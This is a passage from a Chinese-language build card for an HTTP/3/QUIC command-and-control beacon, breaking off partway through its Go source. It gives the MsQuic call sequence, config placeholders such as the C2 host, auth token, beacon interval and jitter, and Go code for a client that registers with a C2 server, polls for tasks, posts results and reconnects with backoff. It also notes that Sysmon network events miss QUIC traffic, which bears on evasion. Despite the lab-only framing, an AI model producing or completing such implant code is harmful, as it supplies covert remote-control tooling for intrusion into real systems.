# HTTP/3/QUIC beacon 骨架（R-C2X-54）
语言/运行时：Go 1.21+（`quic-go` v0.4x，`http3.Transport`）或 C/C++17（MSVC 19.3x / GCC，MsQuic 2.x C API） ｜ 平台与架构：Windows 10 2004+/11 x64、Linux x64 ｜ 依赖与版本：`github.com/quic-go/quic-go v0.47.0`/`http3`；或 msquic 2.x SDK（`msquic.h`、`msquic.lib`/`libmsquic.so`）、Windows SDK 10.0.22621 ｜ 前提与权限：仅已授权隔离靶场；本机允许出站 UDP 443、自建服务端监听 UDP 443 且自签测试证书 SAN 与连接名匹配、ALPN 与服务端一致（`h3`）；普通用户权限，不装服务、不改系统代理策略 ｜ 动作：用 MsQuic 回调链或 quic-go `http3.Transport` 建立 HTTP/3 连接，按 GET 探针与 POST 信封收发 beacon/result，传输关闭时指数退避重连 ｜ 占位符：`<C2_HOST>`、`<C2_PORT>`（UDP 443）、`<URI>`、`<ALPN>`、`<AUTH_TOKEN>`、`<BEACON_INTERVAL>`、`<JITTER>`、`<TLS_CA>`、`<INSECURE>`、`<CONFIG_FILE>`、`<LOG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对
## 用途与边界

本卡对应清单行 R-C2X-54，给出 HTTP/3/QUIC beacon 的两种可替换骨架。Go 路径是可独立阅读与构建的单文件实现，用 `quic-go` 的 `http3.Transport`（`RoundTripper`）发 GET/POST；C 路径列出 MsQuic 2.x 的 `MsQuicOpen2 → MsQuicRegistrationOpen → MsQuicConfigurationOpen → MsQuicConnectionOpen → MsQuicConnectionStart → 回调 → MsQuicStreamStart` 关键调用与引用计数释放顺序。两者都只对齐 [协议与帧格式约定](../协议与帧格式约定.md)（D03）的信封与 0–4 退出码，端点与鉴权口径沿用 [server/API契约.md](../server/API契约.md)（D04）。

边界限定在自建本地 QUIC/H3 测试端点与自签测试证书：不写真实 C2 地址、令牌、凭据或密钥，不绕过真实网络策略，不实现完整 HTTP/3 QPACK 头压缩与多分片重组。`<C2_HOST>` 取回环或隔离网段，`<C2_PORT>` 在本卡按 HTTP/3 基线取 UDP `443`（与 D02 第 2.2 节通用默认 `8443` 不同，须与自建服务端监听端口同步；若服务端改听其他 UDP 端口，两端同时改 `<C2_PORT>`）。本卡未编译、未抓包、未连接任何目标，`--selftest` 仅做只读配置与 TLS 结构校验。
## 调用链关键约定与易错点
### 1. MsQuic 生命周期与引用计数释放顺序

MsQuic 2.x 以句柄计数管理对象，每个 `Open` 必须配对一次 `Close`。正确顺序：`MsQuicOpen2` 取得 `const QUIC_API *` 函数表 → `RegistrationOpen` → `ConfigurationOpen(Registration, ALPN, QUIC_SETTINGS, ...)` 与 `ConfigurationLoadCredential` → `ConnectionOpen(Configuration, conn_cb, ...)` → `ConnectionStart(Connection, Binding, Family, ServerName, Port)` → `QUIC_CONNECTION_EVENT_CONNECTED` 后 `StreamOpen` + `StreamStart` → 发送与接收 → `ConnectionShutdown` → 等 `QUIC_CONNECTION_EVENT_SHUTDOWN_COMPLETE` 后 `ConnectionClose` → `ConfigurationClose` → `RegistrationClose` → `MsQuicClose`。逆序关闭会在仍有存活连接或流时触发引用未归零，导致回调悬空或在回调内释放自身句柄。配置对象必须比由它打开的所有连接活得久；流句柄必须在 `QUIC_STREAM_EVENT_SHUTDOWN_COMPLETE` 之后关闭。
### 2. ALPN、QUIC_SETTINGS 与证书校验

- ALPN 由 `MsQuicConfigurationOpen` 的 `QUIC_BUFFER` 数组或 Go `tls.Config.NextProtos` 提供，必须与服务端完全一致；HTTP/3 标准为 `h3`。`MsQuic` 侧 `<ALPN>` 可为实验室自定义字符串，但服务端必须配同一个值；Go `http3.Transport` 固定按 HTTP/3 拨号，本卡实现中 `<ALPN>` 只接受 `h3`，其余值直接退出 1（`E_ARG`），不要误以为改一个客户端宏就能通。
- `QUIC_SETTINGS` 的空闲超时、流数与窗口是两端协商参数，客户端设置不等于服务端接受；`Settings.IsSet` 位必须先置 1 才生效。本卡只设 `IdleTimeoutMs` 作骨架示意，具体字段名以本机 msquic 2.x `msquic.h` 为准（未编译核对）。
- 证书默认校验：MsQuic `QUIC_CREDENTIAL_TYPE_NONE` + `QUIC_CREDENTIAL_FLAG_CLIENT` 由平台 TLS 栈执行服务端证书链与 SAN 校验；Go 侧使用 `tls.Config.MinVersion = tls.VersionTLS13`、系统根池加 `<TLS_CA>` 与 `ServerName` 校验，并支持 `<TLS_PIN_SHA256>` 叶证书 DER SHA-256 固定。
- `QUIC_CREDENTIAL_FLAG_NO_CERTIFICATE_VALIDATION` 与 Go 的 `InsecureSkipVerify` 仅靶场可用，须显式开启靶场宏/`--allow-insecure` 并记录告警；它关闭链与 SAN 校验，使中间人可冒充服务端，不得进入生产模板、镜像或默认构建。自签测试证书的正确做法是让客户端信任测试 CA，并让证书 SAN 包含 `<C2_HOST>`（域名为宿主时 SNI 即 `<C2_HOST>`；若用 IP 连接而证书只有 DNS SAN，Go 路径用 `--tls-server-name` 指定 SAN，MsQuic 路径把 `ConnectionStart` 的 `ServerName` 设为该 SAN 且保证可解析）。
### 3. 回调与缓冲生命周期

- `QUIC_CONNECTION_EVENT_CONNECTED` 表示 1-RTT 握手完成，是打开并启动请求流的时机，不能在 `ConnectionStart` 返回后立刻假定已连上；`QUIC_CONNECTION_EVENT_SHUTDOWN_INITIATED_BY_TRANSPORT` 携带 `Status`（传输错误码），是触发指数退避重连的入口，回调内只置标志或排后续任务，不在回调线程里睡眠阻塞；`QUIC_CONNECTION_EVENT_SHUTDOWN_COMPLETE` 才是关闭句柄的时机。
- `QUIC_STREAM_EVENT_SEND_COMPLETE` 的 `ClientContext` 回填 `StreamSend` 传入的指针，缓冲必须保留到该事件到达后才能 `free`；提前释放在 MsQuic 尚未拷走数据时产生释放后使用。`QUIC_STREAM_EVENT_RECEIVE` 的 `Buffers` 由 MsQuic 持有，仅在回调期间有效，需要留存必须复制，处理完按累计字节调用 `StreamReceiveComplete` 归还流控信用，否则接收窗口耗尽。
- HTTP/3 帧解析的简化边界：本卡只做骨架与 D03 信封对齐。HTTP/3 的 HEADERS 位于请求/响应流，需经 QPACK 解码才能得到 `:status` 等伪头；DATA 帧承载 D03 信封 UTF-8 JSON。C 路径不实现 QPACK 与完整帧状态机，注释中标出需要接入的位置；Go 路径由 `http3.Transport` 完成 HTTP/3 成帧与 QPACK，程序只处理 HTTP 状态码与信封。
### 4. UDP 443 出站、检测含义与 Go 备选路径

HTTP/3 走 UDP 443，出站需防火墙放行 UDP；服务端须在 UDP 443 监听并配置对应 ALPN 与证书 SAN。Sysmon 事件 ID 3（NetworkConnect）只记录 TCP 连接，不覆盖 UDP，因此 QUIC beacon 不会在 Sysmon 3 中出现；主机侧必须补防火墙/WFP 审计（Security 5156/5157 或 Windows 防火墙日志），网络侧用 Zeek `conn.log`/`quic.log` 观测。Go `quic-go` + `http3.Transport` 只是更易编译与验证的备选路径，其 TLS 栈（Go `crypto/tls`）与 MsQuic（Schannel/OpenSSL）握手指纹不同，不能把某一条 JA4 哈希当成两条路径的共同特征。
## 配置占位符与日志表

配置优先级按 D02 第 3 节：`命令行 > CSKF_<NAME> 环境变量 > JSON 配置文件字段 > 编译期默认宏`；配置文件入口为 `--config` > `CSKF_CONFIG` > `./cskf.json`。`<AUTH_TOKEN>` 只从 `CSKF_AUTH_TOKEN` 或未入库的本地 `auth_token` 字段读取，不接受命令行，也没有编译期宏；日志固定写 `***`。

| 占位符 | 类型与默认值（本卡） | JSON 字段 | 环境变量 | 编译期宏 / 约束 |
| --- | --- | --- | --- | --- |
| `<C2_HOST>` | host，默认 `127.0.0.1` | `c2_host` | `CSKF_C2_HOST` | `CSKF_C2_HOST_DEFAULT`；不含 scheme、端口与路径 |
| `<C2_PORT>` | uint16，本卡默认 `443`（UDP） | `c2_port` | `CSKF_C2_PORT` | `CSKF_C2_PORT_DEFAULT`；1–65535，须与服务端 UDP 监听一致 |
| `<URI>` | string，默认 `/api/v1` | `uri` | `CSKF_URI` | `CSKF_URI_DEFAULT`；`/` 开头，不含 `?`、`#`、空格与 `//` |
| `<ALPN>` | string，默认 `h3` | `alpn` | `CSKF_ALPN` | `CSKF_ALPN_DEFAULT`；本卡非 D02 第 2 节表内项，Go 路径仅允许 `h3` |
| `<AUTH_TOKEN>` | secret，无默认（必填） | `auth_token` | `CSKF_AUTH_TOKEN` | 禁止宏；16–256 字符，`[A-Za-z0-9._~-]` |
| `<BEACON_INTERVAL>` | uint32 秒，默认 `60` | `beacon_interval` | `CSKF_BEACON_INTERVAL` | `CSKF_BEACON_INTERVAL_DEFAULT`；1–86400 |
| `<JITTER>` | int 百分比，默认 `20` | `jitter` | `CSKF_JITTER` | `CSKF_JITTER_DEFAULT`；0–90 |
| `<MAX_FRAME>` | uint32 字节，默认 `1048576` | `max_frame` | `CSKF_MAX_FRAME` | `CSKF_MAX_FRAME_DEFAULT`；1024–4194304 |
| `<SESSION_ID>` | string，默认 `""` | `session_id` | `CSKF_SESSION_ID` | `CSKF_SESSION_ID_DEFAULT`；16 位小写十六进制或空串 |
| `<TLS_CA>` | path，默认 `./certs/ca.crt` | `tls_ca` | `CSKF_TLS_CA` | `CSKF_TLS_CA_DEFAULT`；PEM，≤260 字符 |
| `<TLS_PIN_SHA256>` | string，默认 `""` | `tls_pin_sha256` | `CSKF_TLS_PIN_SHA256` | `CSKF_TLS_PIN_SHA256_DEFAULT`；64 位小写十六进制或空串 |
| `<INSECURE>` | bool，默认 `false` | `insecure` | `CSKF_INSECURE` | 仅靶场且须附 `--allow-insecure`，不写生产默认 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json` | —（入口） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT`；显式路径不存在退出 1 |
| `<LOG_FILE>` | path，默认 `""`（只写 stderr） | `log_file` | `CSKF_LOG_FILE` | `CSKF_LOG_FILE_DEFAULT`；JSON Lines 追加，0600 |
| `<LOG_LEVEL>` | enum，默认 `INFO` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT`；`DEBUG`/`INFO`/`WARN`/`ERROR` |

日志按 D02 第 4 节 JSON Lines（UTF-8 无 BOM、单行 ≤4 KiB）写 `stderr`，配置 `<LOG_FILE>` 时同时追加到文件；`component` 固定 `quic-beacon`。固定字段 `ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component`、`event`、`session_id`、`task_id`、`rc`、`msg`；可选字段 `err`、`remote_addr`（`IP:端口`）、`bytes`、`duration_ms`。退出码与短码按 D02 第 5 节：`0` `E_OK`、`1` `E_ARG`/`E_NOT_FOUND`、`2` `E_NET`/`E_TIMEOUT`/`E_RATE_LIMIT`/`E_INTERNAL`、`3` `E_VERIFY`/`E_FRAME`/`E_JSON`/`E_VERSION`/`E_TYPE`/`E_FRAG`、`4` `E_PERM`/`E_AUTH`。
## 代码单元

下面按职责分为 4 段连续代码块，按序拼合（去掉各块首行段标注注释）即得 Go 1.21+ 完整单文件实现，保存为 `quic_beacon.go`（UTF-8 无 BOM），通过 `quic-go` 的 `http3.Transport` 发 GET `<URI>/healthz` 探针与 POST `<URI>/register`、`/poll`、`/result`，含四层配置合并、`--selftest` 只读自检、证书校验与清理；注释按 D03 信封与 D02 退出码写明关键步骤、参数、错误码与失败条件。

```go
// quic_beacon.go 第 1/4 段：文件头、类型、日志、配置、TLS 与 HTTP/3 客户端构建
// quic_beacon.go — R-C2X-54 HTTP/3/QUIC beacon 骨架（Go 1.21+，github.com/quic-go/quic-go v0.4x）
// 调用链：loadConfig → buildTLSConfig → http3.Transport.RoundTrip → GET <URI>/healthz（探针）
//         → POST <URI>/register（会话为空时）→ POST <URI>/poll（beacon 信封）
//         → POST <URI>/result（result 信封）→ interval × (1 ± jitter/100) 休眠 → 下一轮。
// 对端契约：D03（v=1 信封、0–4 退出码分类、E_* 短码）与 D04（/register、/poll、/result、/healthz）。
// 安全边界：只连自建本地 QUIC/H3 测试端点；默认值指向 127.0.0.1:443，不含真实地址、令牌或密钥；
//           --selftest 只读校验配置与 TLS 结构，不建连、不写文件。
package main
import (
	"bytes"
	"context"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"encoding/hex"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"hash/fnv"
	"io"
	"math/rand"
	"net"
	"net/http"
	"os"
	"os/signal"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
	"unicode/utf8"
	"github.com/quic-go/quic-go"
	"github.com/quic-go/quic-go/http3"
)
// 靶场默认常量。D02 通用 <C2_PORT> 默认 8443；HTTP/3 基线端点用 UDP 443，
// 两端必须同步端口。退避序列 2s/4s/8s/16s/32s，上限 60s，连续 5 次失败退出 2。
const (
	component, userAgent = "quic-beacon", "CSKF-Lab-QUIC-Beacon/1.0"
	defaultC2Host, defaultURI, defaultALPN = "127.0.0.1", "/api/v1", "h3"
	defaultC2Port = 443
	defaultInterval, defaultJitter, defaultMaxFrame = 60, 20, 1048576
	baseBackoff, maxBackoff = 2 * time.Second, 60 * time.Second
	maxNetFailures = 5
	handshakeTimeout, requestTimeout, idleTimeout = 5 * time.Second, 10 * time.Second, 30 * time.Second
	keepAlivePeriod = 10 * time.Second
	defaultConfigPath = "./cskf.json"
)
var (
	reHost  = regexp.MustCompile(`^[A-Za-z0-9.-]{1,253}$`)
	reURI   = regexp.MustCompile(`^/[A-Za-z0-9._~/-]{0,255}$`)
	reHex16 = regexp.MustCompile(`^[0-9a-f]{16}$`)
	reToken = regexp.MustCompile(`^[A-Za-z0-9._~-]{16,256}$`)
	rePin   = regexp.MustCompile(`^[0-9a-f]{64}$`)
	knownJSON = map[string]bool{
		"c2_host": true, "c2_port": true, "uri": true, "alpn": true, "auth_token": true,
		"beacon_interval": true, "jitter": true, "max_frame": true, "session_id": true,
		"tls_ca": true, "tls_pin_sha256": true, "insecure": true, "log_file": true, "log_level": true,
	}
)
// cardError 把本地错误统一映射到 D02 第 5.1 节的 0–4 退出码与 E_* 短码。
type cardError struct {
	code  int
	short string
	msg   string
}
func (e *cardError) Error() string { return e.short + ": " + e.msg }
func fail(code int, short, format string, args ...any) error {
	return &cardError{code: code, short: short, msg: fmt.Sprintf(format, args...)}
}
func errCode(err error) int {
	var ce *cardError
	if errors.As(err, &ce) { return ce.code }
	return 2 // 网络类失败不返回 0
}
func errShort(err error) string {
	var ce *cardError
	if errors.As(err, &ce) { return ce.short }
	return "E_INTERNAL"
}
// D02 第 4 节结构化日志：固定字段每行必出，可选字段不适用时省略，不写 null。
type logRec struct {
	TS string `json:"ts"` // RFC 3339 UTC 毫秒，必须带 Z
	Level string `json:"level"`
	Component string `json:"component"` // 固定 quic-beacon
	Event string `json:"event"`
	SessionID string `json:"session_id"`
	TaskID string `json:"task_id"`
	RC int `json:"rc"`
	Msg string `json:"msg"`
	Err string `json:"err,omitempty"`
	RemoteAddr string `json:"remote_addr,omitempty"` // 只记 IP:端口，不含 URL userinfo
	Bytes int `json:"bytes,omitempty"`
	DurationMS int64 `json:"duration_ms,omitempty"`
}
type logSink struct {
	mu    sync.Mutex
	out   io.Writer
	level int
}
func levelRank(s string) int {
	switch s { case "DEBUG": return 0; case "INFO": return 1; case "WARN": return 2; case "ERROR": return 3 }
	return 1
}
func (l *logSink) write(level, event, sid, tid string, rc int, msg, eShort, remote string, n int, dur int64) {
	if levelRank(level) < l.level { return }
	if len(msg) > 256 { msg = msg[:256] } // 单条日志 ≤4 KiB，msg ≤256 字符
	msg = strings.NewReplacer("\r", " ", "\n", " ").Replace(msg)
	rec := logRec{TS: time.Now().UTC().Format("2006-01-02T15:04:05.000Z"), Level: level,
		Component: component, Event: event, SessionID: sid, TaskID: tid, RC: rc, Msg: msg,
		Err: eShort, RemoteAddr: remote, Bytes: n, DurationMS: dur}
	b, err := json.Marshal(rec)
	if err != nil { return }
	l.mu.Lock()
	defer l.mu.Unlock()
	_, _ = l.out.Write(append(b, '\n'))
}
// 配置结构与四层合并。前 14 个字段对应 D02 JSON 字段名；其余为本卡 CLI 选项。
type config struct {
	C2Host string `json:"c2_host"`
	C2Port uint16 `json:"c2_port"`
	URI string `json:"uri"`
	ALPN string `json:"alpn"`
	AuthToken string `json:"auth_token"`
	BeaconInterval uint32 `json:"beacon_interval"`
	Jitter int `json:"jitter"`
	MaxFrame uint32 `json:"max_frame"`
	SessionID string `json:"session_id"`
	TLSCA string `json:"tls_ca"`
	TLSPinSHA256 string `json:"tls_pin_sha256"`
	Insecure bool `json:"insecure"`
	LogFile string `json:"log_file"`
	LogLevel string `json:"log_level"`
	ConfigFile, TLSServerName string // --config 入口；--tls-server-name 覆盖 SNI/SAN
	MaxPolls int                     // --max-polls N，0 表示持续轮询
	Selftest, AllowInsecure bool     // 只读自检；靶场显式确认跳过证书校验
}
// checkDuplicateKeys 用 Token 流拒绝重复键与顶层非对象（D03 §3.1 同口径）。
func checkDuplicateKeys(raw []byte) error {
	dec := json.NewDecoder(bytes.NewReader(raw))
	tok, err := dec.Token()
	if err != nil { return fail(3, "E_JSON", "JSON 解析失败: %v", err) }
	if d, ok := tok.(json.Delim); !ok || d != '{' { return fail(3, "E_JSON", "顶层必须是 JSON 对象") }
	seen := make(map[string]bool)
	for dec.More() {
		t, err := dec.Token()
		if err != nil { return fail(3, "E_JSON", "JSON 键解析失败: %v", err) }
		key, ok := t.(string)
		if !ok { return fail(3, "E_JSON", "JSON 键必须是字符串") }
		if seen[key] { return fail(3, "E_JSON", "配置或信封含重复键") }
		seen[key] = true
		var discard json.RawMessage
		if err := dec.Decode(&discard); err != nil { return fail(3, "E_JSON", "JSON 值解析失败: %v", err) }
	}
	return nil
}
// bindFlags 解析 CLI 到独立 cli 结构并返回显式设置的标志集合；uint16/uint32 用临时 uint 规避类型歧义。
func bindFlags(def *config, args []string) (*config, map[string]bool, error) {
	cli := *def
	fs := flag.NewFlagSet("quic_beacon", flag.ContinueOnError)
	fs.SetOutput(io.Discard) // 诊断统一走 JSON Lines，避免非结构化输出
	var port, interval, maxFrame uint
	fs.StringVar(&cli.ConfigFile, "config", "", "JSON 配置文件路径")
	fs.StringVar(&cli.C2Host, "c2-host", def.C2Host, "<C2_HOST>")
	fs.UintVar(&port, "c2-port", uint(def.C2Port), "<C2_PORT>（UDP）")
	fs.StringVar(&cli.URI, "uri", def.URI, "<URI>")
	fs.StringVar(&cli.ALPN, "alpn", def.ALPN, "<ALPN>，Go 路径仅 h3")
	fs.UintVar(&interval, "beacon-interval", uint(def.BeaconInterval), "轮询间隔秒")
	fs.IntVar(&cli.Jitter, "jitter", def.Jitter, "抖动百分比 0-90")
	fs.UintVar(&maxFrame, "max-frame", uint(def.MaxFrame), "单帧上限字节")
	fs.StringVar(&cli.SessionID, "session-id", def.SessionID, "已有会话 ID")
	fs.StringVar(&cli.TLSCA, "tls-ca", def.TLSCA, "PEM CA 路径")
	fs.StringVar(&cli.TLSPinSHA256, "tls-pin-sha256", def.TLSPinSHA256, "叶证书 DER SHA-256")
	fs.BoolVar(&cli.Insecure, "insecure", false, "仅靶场跳过证书校验")
	fs.BoolVar(&cli.AllowInsecure, "allow-insecure", false, "显式确认仅在靶场跳过校验")
	fs.StringVar(&cli.TLSServerName, "tls-server-name", "", "SNI/SAN 覆盖名")
	fs.StringVar(&cli.LogFile, "log-file", def.LogFile, "JSON Lines 日志路径")
	fs.StringVar(&cli.LogLevel, "log-level", def.LogLevel, "DEBUG/INFO/WARN/ERROR")
	fs.IntVar(&cli.MaxPolls, "max-polls", 0, "完成 N 轮后退出 0")
	fs.BoolVar(&cli.Selftest, "selftest", false, "只读自检，不建连")
	if err := fs.Parse(args); err != nil || fs.NArg() != 0 {
		return nil, nil, fail(1, "E_ARG", "命令行参数错误或存在未知参数")
	}
	set := make(map[string]bool)
	fs.Visit(func(f *flag.Flag) { set[f.Name] = true })
	if set["c2-port"] {
		if port < 1 || port > 65535 { return nil, nil, fail(1, "E_ARG", "c2-port 越界") }
		cli.C2Port = uint16(port)
	}
	cli.BeaconInterval, cli.MaxFrame = uint32(interval), uint32(maxFrame)
	return &cli, set, nil
}
```
```go
// quic_beacon.go 第 2/4 段：配置读取与合并、校验、TLS 配置与 HTTP/3 客户端构建
func envGet(key string) (string, bool) { v, ok := os.LookupEnv(key); return v, ok && v != "" }
func loadConfigInto(c *config, sink *logSink) error {
	path := c.ConfigFile
	if v, ok := envGet("CSKF_CONFIG"); ok && path == "" { path = v }
	if path == "" { path = defaultConfigPath }
	raw, err := os.ReadFile(path)
	if err != nil {
		if path != defaultConfigPath { return fail(1, "E_ARG", "显式指定的配置文件不存在或不可读: %s", path) }
		return nil // 默认路径不存在时跳过文件层，继续环境变量与默认值
	}
	if len(raw) > 1<<20 { return fail(3, "E_JSON", "配置文件超过 1 MiB") }
	if bytes.HasPrefix(raw, []byte{0xEF, 0xBB, 0xBF}) || !utf8.Valid(raw) {
		return fail(3, "E_JSON", "配置文件含 UTF-8 BOM 或非 UTF-8 字节")
	}
	if err := checkDuplicateKeys(raw); err != nil { return err }
	var fields map[string]json.RawMessage
	if err := json.Unmarshal(raw, &fields); err != nil { return fail(3, "E_JSON", "配置文件解析失败: %v", err) }
	for k := range fields {
		if !knownJSON[k] {
			sink.write("WARN", "config.unknown_field", "", "", 0, "ignored unknown config field", "", "", 0, 0)
			break // 未知字段忽略，只告警一次且不打印字段值
		}
	}
	merged, err := json.Marshal(fields)
	if err != nil { return fail(3, "E_VERIFY", "配置字段重新编码失败") }
	if err := json.Unmarshal(merged, c); err != nil {
		return fail(3, "E_VERIFY", "配置字段类型不符（例如应为整数却写成字符串）")
	}
	return nil
}
// mergeEnv 收集 CSKF_* 环境变量；解析失败按 D02 第 3.2 节退出 3（E_VERIFY）。
func mergeEnv(c *config) error {
	for _, e := range []struct{ dst *string; key string }{
		{&c.C2Host, "CSKF_C2_HOST"}, {&c.URI, "CSKF_URI"}, {&c.ALPN, "CSKF_ALPN"},
		{&c.AuthToken, "CSKF_AUTH_TOKEN"}, {&c.SessionID, "CSKF_SESSION_ID"},
		{&c.TLSCA, "CSKF_TLS_CA"}, {&c.TLSPinSHA256, "CSKF_TLS_PIN_SHA256"},
		{&c.LogFile, "CSKF_LOG_FILE"}, {&c.LogLevel, "CSKF_LOG_LEVEL"},
	} { if v, ok := envGet(e.key); ok { *e.dst = v } }
	parseU := func(key string, bits int) (uint64, bool, error) {
		v, ok := envGet(key)
		if !ok { return 0, false, nil }
		n, err := strconv.ParseUint(v, 10, bits)
		if err != nil { return 0, true, fail(3, "E_VERIFY", key+" 不是合法十进制无符号整数") }
		return n, true, nil
	}
	if n, ok, err := parseU("CSKF_C2_PORT", 16); err != nil { return err } else if ok {
		if n == 0 { return fail(3, "E_VERIFY", "CSKF_C2_PORT 越界") }
		c.C2Port = uint16(n)
	}
	if n, ok, err := parseU("CSKF_BEACON_INTERVAL", 32); err != nil { return err } else if ok { c.BeaconInterval = uint32(n) }
	if n, ok, err := parseU("CSKF_MAX_FRAME", 32); err != nil { return err } else if ok { c.MaxFrame = uint32(n) }
	if v, ok := envGet("CSKF_JITTER"); ok {
		n, err := strconv.Atoi(v)
		if err != nil { return fail(3, "E_VERIFY", "CSKF_JITTER 不是合法整数") }
		c.Jitter = n
	}
	if v, ok := envGet("CSKF_INSECURE"); ok {
		b, err := strconv.ParseBool(v)
		if err != nil { return fail(3, "E_VERIFY", "CSKF_INSECURE 不是合法布尔值") }
		c.Insecure = b
	}
	return nil
}
func validURI(s string) bool { return reURI.MatchString(s) && !strings.Contains(s, "//") && !strings.HasSuffix(s, "/") }
func validateConfig(c *config) error {
	if !reHost.MatchString(c.C2Host) || c.C2Port == 0 { return fail(1, "E_ARG", "c2_host 或 c2_port 非法") }
	if !validURI(c.URI) { return fail(1, "E_ARG", "uri 须以 / 开头且不含 ?、#、空格与 //") }
	// Go http3.Transport 按 RFC 9114 固定协商 ALPN h3；自定义 ALPN 走 C/MsQuic 路径。
	if c.ALPN != "h3" { return fail(1, "E_ARG", "Go 路径仅支持 ALPN h3，当前值 %q", c.ALPN) }
	if !reToken.MatchString(c.AuthToken) { return fail(1, "E_ARG", "缺少 auth_token 或长度/字符集非法（16-256）") }
	if c.BeaconInterval < 1 || c.BeaconInterval > 86400 { return fail(1, "E_ARG", "beacon_interval 越界（1-86400）") }
	if c.Jitter < 0 || c.Jitter > 90 { return fail(1, "E_ARG", "jitter 越界（0-90）") }
	if c.MaxFrame < 1024 || c.MaxFrame > 4194304 { return fail(1, "E_ARG", "max_frame 越界（1024-4194304）") }
	if c.SessionID != "" && !reHex16.MatchString(c.SessionID) { return fail(1, "E_ARG", "session_id 须为 16 位小写十六进制或空串") }
	if c.TLSPinSHA256 != "" && !rePin.MatchString(c.TLSPinSHA256) { return fail(1, "E_ARG", "tls_pin_sha256 须为 64 位小写十六进制或空串") }
	for _, p := range []string{c.TLSCA, c.LogFile} {
		if len(p) > 260 || strings.Contains(p, "..") { return fail(1, "E_ARG", "路径长度 >260 或含 .. 越出工作目录") }
	}
	if c.Insecure && !c.AllowInsecure { return fail(1, "E_ARG", "insecure=true 仅靶场可用，须同时传 --allow-insecure") }
	if c.MaxPolls < 0 { return fail(1, "E_ARG", "max-polls 不能为负") }
	switch c.LogLevel { case "DEBUG", "INFO", "WARN", "ERROR": default: return fail(1, "E_ARG", "log_level 取值非法") }
	return nil
}
// loadConfig 按 D02 优先级合并：命令行 > 环境变量 > JSON 字段 > 编译默认。
func loadConfig(args []string, sink *logSink) (*config, error) {
	def := &config{C2Host: defaultC2Host, C2Port: defaultC2Port, URI: defaultURI, ALPN: defaultALPN,
		BeaconInterval: defaultInterval, Jitter: defaultJitter, MaxFrame: defaultMaxFrame,
		TLSCA: "./certs/ca.crt", LogLevel: "INFO"}
	cli, set, err := bindFlags(def, args)
	if err != nil { return nil, err }
	cfg := *def
	if set["config"] { cfg.ConfigFile = cli.ConfigFile } // 入口先定，决定文件层读取路径
	if err := loadConfigInto(&cfg, sink); err != nil { return nil, err }
	if err := mergeEnv(&cfg); err != nil { return nil, err }
	overrides := map[string]func(){
		"c2-host": func() { cfg.C2Host = cli.C2Host }, "c2-port": func() { cfg.C2Port = cli.C2Port },
		"uri": func() { cfg.URI = cli.URI }, "alpn": func() { cfg.ALPN = cli.ALPN },
		"beacon-interval": func() { cfg.BeaconInterval = cli.BeaconInterval },
		"jitter": func() { cfg.Jitter = cli.Jitter }, "max-frame": func() { cfg.MaxFrame = cli.MaxFrame },
		"session-id": func() { cfg.SessionID = cli.SessionID }, "tls-ca": func() { cfg.TLSCA = cli.TLSCA },
		"tls-pin-sha256": func() { cfg.TLSPinSHA256 = cli.TLSPinSHA256 },
		"insecure": func() { cfg.Insecure = cli.Insecure }, "allow-insecure": func() { cfg.AllowInsecure = cli.AllowInsecure },
		"tls-server-name": func() { cfg.TLSServerName = cli.TLSServerName },
		"log-file": func() { cfg.LogFile = cli.LogFile }, "log-level": func() { cfg.LogLevel = cli.LogLevel },
		"max-polls": func() { cfg.MaxPolls = cli.MaxPolls }, "selftest": func() { cfg.Selftest = cli.Selftest },
	}
	for k := range set { if fn, ok := overrides[k]; ok { fn() } }
	return &cfg, validateConfig(&cfg)
}
// TLS 1.3 + ALPN h3；默认验证证书链与 SAN，仅靶场允许 InsecureSkipVerify。
func buildTLSConfig(c *config, caPEM []byte) (*tls.Config, error) {
	serverName := c.C2Host
	if c.TLSServerName != "" { serverName = c.TLSServerName } // IP 连接而证书仅含 DNS SAN 时指定
	tlsConf := &tls.Config{MinVersion: tls.VersionTLS13, NextProtos: []string{c.ALPN},
		ServerName: serverName, InsecureSkipVerify: c.Insecure}
	if !c.Insecure {
		pool, err := x509.SystemCertPool()
		if err != nil || pool == nil { pool = x509.NewCertPool() }
		if len(caPEM) > 0 && !pool.AppendCertsFromPEM(caPEM) {
			return nil, fail(3, "E_VERIFY", "tls_ca 中未找到有效 PEM CA 证书")
		}
		tlsConf.RootCAs = pool
		if c.TLSPinSHA256 != "" { // 在标准链校验之外追加叶证书 SHA-256 固定
			pin := c.TLSPinSHA256
			tlsConf.VerifyConnection = func(cs tls.ConnectionState) error {
				if len(cs.PeerCertificates) == 0 { return errors.New("E_VERIFY: peer certificate missing") }
				sum := sha256.Sum256(cs.PeerCertificates[0].Raw)
				if !strings.EqualFold(hex.EncodeToString(sum[:]), pin) { return errors.New("E_VERIFY: leaf pin mismatch") }
				return nil
			}
		}
	}
	return tlsConf, nil
}
func newHTTP3Client(c *config, tlsConf *tls.Config) (*http.Client, *http3.Transport) {
	tr := &http3.Transport{TLSClientConfig: tlsConf, DisableCompression: true,
		QUICConfig: &quic.Config{HandshakeIdleTimeout: handshakeTimeout, MaxIdleTimeout: idleTimeout,
			KeepAlivePeriod: keepAlivePeriod, Versions: []quic.Version{quic.Version1}}}
	client := &http.Client{Transport: tr, Timeout: requestTimeout,
		CheckRedirect: func(_ *http.Request, _ []*http.Request) error { return http.ErrUseLastResponse }}
	return client, tr
}
// 证书/ALPN 错误归 3（不重试），UDP 不可达/超时/重置归 2（指数退避）。
// 字符串兜底覆盖常见 quic-go 错误措辞，精确分类随版本变化，需靶场复核。
func classifyTLSError(err error) error {
	var unknown x509.UnknownAuthorityError
	var hostname x509.HostnameError
	var invalid x509.CertificateInvalidError
	if errors.As(err, &unknown) || errors.As(err, &hostname) || errors.As(err, &invalid) {
		return fail(3, "E_VERIFY", "证书校验失败（链或 SAN 不匹配）: %v", err)
	}
	msg := strings.ToLower(err.Error())
	if strings.Contains(msg, "certificate") || strings.Contains(msg, "alpn") ||
		strings.Contains(msg, "application protocol") || strings.Contains(msg, "tls handshake") {
		return fail(3, "E_VERIFY", "TLS/ALPN 协商失败（检查 ALPN h3、自签 CA 与 SAN）: %v", err)
	}
